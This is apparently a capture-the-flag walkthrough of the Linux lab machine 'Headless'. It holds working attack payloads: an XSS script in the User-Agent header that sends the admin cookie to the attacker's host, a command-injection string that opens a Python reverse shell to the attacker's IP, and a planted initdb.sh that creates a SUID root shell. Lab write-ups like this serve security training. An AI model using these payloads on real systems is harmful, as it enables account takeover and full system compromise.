**Operating system:** Linux
**Difficulty:** Easy

## 1. Reconnaissance

### 1.1. Port scanning

We start by enumerating the target machine's ports to identify which are open and which services are available. This first stage lets us understand the attack surface and get an initial idea of how the system is configured.

First we use RustScan to identify the open ports:

```
# rustscan to scan the target's ports
rustscan -a $target --ulimit 5000 -g > scan.txt

# save the output in the ports variable
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Once the ports are identified, we use Nmap for a more detailed enumeration of the services and their versions:

```
nmap -p$ports -sSVC -Pn -n --min-rate 5000 -oN scan2.txt $target -vvv
```

**Scan result:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
5000/tcp open  upnp?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We find two open ports:

- **22/tcp (SSH):** uses OpenSSH 9.2p1 on Debian. This service allows remote connections to the system, although we do not yet have credentials to authenticate.
- **5000/tcp:** Nmap does not identify the service correctly and classifies it as `upnp?`. However, accessing it through a browser we confirm it corresponds to a web application.

Since port 5000 lets us access an HTTP application, we continue enumerating it to identify the available features and possible vulnerabilities.

### 1.2. HTTP enumeration

Accessing the web application we find a page indicating the service is not available yet. The interface shows a counter stating it will be available in 24 days and also includes a button that redirects us to a support section.

<img src="/budahacksecurity/uploads/md_images/headless/cap1.png" style="max-width:100%; border-radius:8px;">

Although it initially looks like a simple page, we decide to investigate the available features and check how the application processes the data we provide.

Accessing the support section we find a form that lets us send reports to the administrators. To check whether there is any validation mechanism, we enter a basic Cross-Site Scripting (XSS) payload:

```
<script>alert('XSS')</script>
```

<img src="/budahacksecurity/uploads/md_images/headless/cap2.png" style="max-width:100%; border-radius:8px;">

Instead of executing the JavaScript, the application shows a message indicating a hacking attempt has been detected, that our IP address has been flagged and that the report was sent to the administrators.

This behaviour indicates there is some detection mechanism blocking certain inputs. However, one detail catches our attention: the application shows information about the request that has been sent to the administrators.

We also identify a cookie called **is_admin**.

This cookie seems to be related to the application's authorisation mechanism, so we will keep it in mind during exploitation.

<img src="/budahacksecurity/uploads/md_images/headless/cap3.png" style="max-width:100%; border-radius:8px;">

#### 1.2.1. Web fuzzing

To discover other routes available in the application, we perform web fuzzing using FFUF and a SecLists directory list.

```
ffuf -c -ic -u http://10.129.118.122:5000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt

support                 [Status: 200, Size: 2363, Words: 836, Lines: 93, Duration: 116ms]
dashboard               [Status: 500, Size: 265, Words: 33, Lines: 6, Duration: 127ms]
```

During the scan we find two interesting routes:

- **/support:** corresponds to the support section we had already identified.
- **/dashboard:** returns an HTTP 500 code, indicating the server encountered an internal error while processing the request.

The `/dashboard` route is especially interesting because it could correspond to an administrative panel.

When trying to access it directly, we cannot view its content correctly. This leads us to investigate whether there is any authorisation mechanism based on cookies or sessions.

<img src="/budahacksecurity/uploads/md_images/headless/cap4.png" style="max-width:100%; border-radius:8px;">

Analysing the form's behaviour with Burp Suite, we observe that the application detects certain HTML characters when they are entered in the `message` parameter.

However, it also shows information from the request's HTTP headers. This is important because the headers contain additional data the server receives along with the form.

For this reason, we decide to investigate whether any of those headers is shown without proper sanitisation when the administrators review the reports.

## 2. Exploitation

After several tests, we identify that the filter applied to the `message` parameter does not correctly protect the HTTP headers.

In particular, we discover that the `User-Agent` header is also shown in the information the administrators later review.

This gives us a possible way to introduce HTML or JavaScript content without directly using the field that triggers the filter.

<img src="/budahacksecurity/uploads/md_images/headless/cap5.png" style="max-width:100%; border-radius:8px;">

To check whether we can really execute JavaScript, we modify the HTTP request's `User-Agent` header and enter the following payload:

```
<script>alert('XSS')</script>
```

<img src="/budahacksecurity/uploads/md_images/headless/cap6.png" style="max-width:100%; border-radius:8px;">

This time we manage to execute the JavaScript code when the content is viewed by the administrator.

With this test we confirm the presence of a **Blind Stored Cross-Site Scripting (Blind Stored XSS)** vulnerability.

It works as follows: when we send a support report, the application keeps information about our request, including its HTTP headers.

Later, the administrator reviews the reports and views that information. If the `User-Agent` header content is incorporated into the page without proper sanitisation, the browser interprets the HTML content and runs the injected JavaScript.

It is a stored XSS because the submitted content stays associated with the report until it is viewed. We call it blind because we do not need to see the execution directly in our browser: the code runs in the administrator's browser.

In this scenario, we will take advantage of that JavaScript execution to obtain information accessible from the administrative session and access the application's restricted features.

### 2.1. Stealing the cookie

Once the XSS vulnerability is confirmed, the next goal is to obtain the administrator's cookie.

Earlier we identified a cookie called `is_admin`, so we want to check whether we can obtain its value when the administrator views our report.

For that we use JavaScript and the `document.cookie` property, which lets us access the cookies available to the current document, as long as they are not protected with the `HttpOnly` attribute.

The payload we use to send the cookie to our attacking machine is:

```
<script>
var i = new Image();
i.src = "http://10.10.17.211:8000/?c=" + encodeURIComponent(document.cookie);
</script>
```

The address `10.10.17.211` corresponds to our attacking machine within the Hack The Box VPN network and port `8000` will be used to receive the information.

Once the payload is ready, we start an HTTP server on our attacking machine:

```
python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.161.150 - - [27/Dec/2026 13:24:21] "GET /?c=is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0 HTTP/1.1" 200 -
```

In the logs we can see a request from the target machine containing the cookie value:

`is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0`

This confirms we managed to receive information from the browser that viewed our report.

The cookie is made up of an encoded value and a signature. Decoding the first part, `ImFkbWluIg`, we get the JSON text `"admin"`.

The second part corresponds to a signature that lets the server check the value's integrity. Therefore, it is not enough to modify our user cookie and change its content to `admin`, since we would also need to generate a valid signature.

In our case, we managed to obtain the legitimate administrative session cookie through the XSS.

To use it, we replace the value of our `is_admin` cookie with the one we just captured and access the dashboard again.

This way we get into the administrative panel without having the administrator's credentials.

<img src="/budahacksecurity/uploads/md_images/headless/headless-1.png" style="max-width:100%; border-radius:8px;">

### 2.2. Initial access

Once inside the administrative dashboard, we find an interface that lets us generate reports by selecting a date.

When pressing the button to generate the report, the application returns the following message:

**System are up and running!**

This behaviour catches our attention because the functionality seems to perform some operation related to the operating system.

To investigate how it works, we intercept the request with Burp Suite and observe that the selected date is sent through a parameter called `date`.

From this point on, our goal is to check whether we can manipulate that parameter to make the server run additional commands.

#### 2.2.1. Command injection (OS Command Injection)

To check whether the date parameter is incorporated into a system command, we run a test by introducing the `;` character.

In Linux, the semicolon lets us separate different instructions within the same line. If the application incorporates our input directly into a command run through a shell, we could make a second instruction run.

We modify the `date` parameter's value to run the following test:

```
date=2023-09-03 ; id
```

The test succeeds and we manage to run the `id` command on the server.

With this we confirm the presence of an **OS Command Injection** vulnerability.

The problem is in the processing of the `date` parameter: the application lets user-controlled information influence an operating system operation without correctly separating the data from the instructions that must be run.

<img src="/budahacksecurity/uploads/md_images/headless/headless-2.png" style="max-width:100%; border-radius:8px;">

Now that we can run commands on the server, the next goal is to get an interactive session to continue the local enumeration.

#### 2.2.2. Getting a reverse shell as dvir

After confirming the command injection, we decide to obtain a reverse shell to have an interactive terminal on the target machine.

To receive the connection, we prepare a listener on our machine using Penelope.

The payload used is the following:

```
date=2023-09-08;python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.10.17.211",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

In this case, Python establishes a TCP connection to our IP address and redirects the terminal's input, output and error channels to the socket.

```
sudo penelope -p 443
[+] [New Reverse Shell] => headless 10.129.161.150 Linux-x86_64 dvir(1000) Session ID <1>
dvir@headless:~/app$
```

As we can see, we correctly receive the connection and get an interactive terminal as the user `dvir`.

With this we complete the initial access to the machine.

## 3. Post-exploitation

### 3.1. Enumerating privileges

Once inside the system, we start by reviewing the current user's permissions to identify possible commands we can run with elevated privileges.

For that we use `sudo -l`, which lets us check the sudo rules associated with the user:

```
dvir@headless:~$ sudo -l
Matching Defaults entries for dvir on headless:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

We find something interesting: the user `dvir` can run `/usr/bin/syscheck` as any user, including `root`, without needing to provide a password.

This represents a possible privilege escalation path, so we must analyse exactly what the program does before running it with elevated permissions.

First we check the file's permissions:

```
dvir@headless:~$ ls -la /usr/bin/syscheck
-r-xr-xr-x 1 root root 768 Feb  2  2024 /usr/bin/syscheck
```

We observe that the file belongs to `root`. In addition, our user has read and execute permissions, but no write permission, so we cannot modify the file directly.

However, having read permission lets us analyse its content and check whether it runs other programs or scripts we can control.

Next, we run the program through sudo to observe its behaviour:

```
dvir@headless:~$ sudo syscheck
Last Kernel Modification Time: 01/02/2024 10:05
Available disk space: 2.0G
System load average:  0.00, 0.00, 0.00
Database service is not running. Starting it...
```

The program shows system information, but one message catches our attention in particular:

`Database service is not running. Starting it...`

To understand how it performs this operation, we decide to analyse its source code:

```
dvir@headless:~$ cat /usr/bin/syscheck
#!/bin/bash

if [ "$EUID" -ne 0 ]; then
  exit 1
fi

...

if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
else
  /usr/bin/echo "Database service is running."
fi

exit 0
```

Reviewing the code we find an especially interesting instruction:

`./initdb.sh 2>/dev/null`

This line runs a second script called `initdb.sh`.

Here we find the problem: the program uses a relative path (`./initdb.sh`) instead of an absolute one.

This means the file is looked up in the process's current working directory, and not necessarily in the directory where `/usr/bin/syscheck` is located.

We also observe that the program checks the `$EUID` value and exits if it is not `0`. This means it needs to run with effective root privileges to continue. Since we can run `syscheck` through sudo, this condition is met during its execution.

Therefore, if we run the program from a directory we can control and place a file called `initdb.sh` there, we can make the privileged process run our own script.

### 3.2. Relative Path Abuse

To understand why this situation is a vulnerability, we must recall how relative paths work in Linux.

A relative path depends on the current working directory. For example, when a program runs `./initdb.sh`, the system looks that file up in the directory the process is running from.

In our case, `sudo` runs `syscheck` with root privileges, but keeps the working directory from which the command is invoked.

Therefore, if we run the program from our home directory, we can place our own `initdb.sh` there and make it run by the privileged process.

To check this, we create our own `initdb.sh` file in `dvir`'s home directory:

```
cat > initdb.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/poc
chown root:root /tmp/poc
chmod 6777 /tmp/poc
EOF
```

**Explanation of the instructions:**

- `cp /bin/bash /tmp/poc`: copies the original Bash executable to `/tmp/poc`, so we have a copy whose permissions we can modify.
- `chown root:root /tmp/poc`: changes the file's owner and group so both belong to `root`.
- `chmod 6777 /tmp/poc`: modifies the file's permissions. The first digit activates the SUID and SGID bits.

**Why do we run `chown` before `chmod`?**

Because when we change a file's owner with `chown`, Linux may remove the SUID and SGID bits as a security measure. That is why we first set the file to belong to `root` and then configure the special permissions.

Next, we grant execute permission to our script:

```
chmod +x initdb.sh
```

Once the file is ready, we run the program authorised by sudo again:

```
sudo /usr/bin/syscheck
```

During execution we see the message:

```
Database service is not running. Starting it...
```

This message appears because `syscheck` does not find a process called `initdb.sh` and enters the condition that runs the script.

Since the program is running with effective root privileges and uses the relative path `./initdb.sh`, it ends up running the file we created in our working directory.

Finally, we check the generated file and try to run Bash keeping the effective privileges:

```
ls -la /tmp/poc
/tmp/poc -p
```

The `-p` parameter activates Bash's privileged mode. This prevents the shell from dropping the effective privileges it obtained through the SUID bit.

To confirm the escalation was done correctly, we check the process's identity with `id`. If the output shows `euid=0(root)`, the escalation succeeded.

<img src="/budahacksecurity/uploads/md_images/headless/headless-3.png" style="max-width:100%; border-radius:8px;">

This demonstrates that, although the process was started by the user `dvir`, it is operating with effective administrator privileges, giving us a root shell and completing the Headless machine.

**Note on permissions:** the `6777` mode activates SUID and SGID, but also grants read, write and execute permissions to everyone. It is therefore an overly permissive configuration. For this exploitation, the SUID bit is enough; a less open configuration for a SUID binary would be `4755`.
